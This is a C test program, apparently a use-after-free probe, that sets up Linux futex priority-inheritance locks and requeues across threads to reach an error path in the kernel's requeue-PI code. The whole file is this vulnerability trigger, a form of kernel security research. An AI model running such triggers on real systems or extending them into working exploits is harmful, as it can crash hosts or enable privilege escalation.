/* uaf3_test.c — waiter 自持 target，触发 futex_proxy_trylock_atomic 的 -EDEADLK */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target, *f_wait, *f_chain;
static volatile int waiter_ready, owner_started;

static long fop(volatile uint32_t *u, int op, uint32_t val, void *to, void *u2, uint32_t v3) {
  return syscall(SYS_futex, u, op, val, to, u2, v3);
}

static void *waiter(void *x) {
  (void)x;
  long lt = fop(f_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);   /* waiter OWNS target */
  printf("waiter lock target ret=%ld errno=%d tid=%d\n", lt, errno, gettid());
  waiter_ready = 1;
  while (!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts); ts.tv_sec += 5;
  long w = fop(f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts, f_target, 0);
  printf("waiter wait ret=%ld errno=%d\n", w, errno);
  return NULL;
}

static void *owner(void *x) {
  (void)x;
  while (!waiter_ready) usleep(1000);
  owner_started = 1;
  long lc = fop(f_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  printf("owner lock chain ret=%ld errno=%d\n", lc, errno);
  return NULL;
}

int main(void) {
  f_target = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  f_wait   = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  f_chain  = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  *f_target = 0; *f_wait = 0; *f_chain = 0;
  pthread_t tw, to;
  pthread_create(&tw, NULL, waiter, NULL);
  usleep(50000);
  pthread_create(&to, NULL, owner, NULL);
  usleep(200000);
  printf("before requeue: target_val=%u wait_val=%u chain_val=%u\n", *f_target, *f_wait, *f_chain);
  long r = fop(f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void*)1, f_target, 0);
  printf("REQUEUE ret=%ld errno=%d target_after=%u\n", r, errno, *f_target);
  fop(f_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  fop(f_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return 0;
}
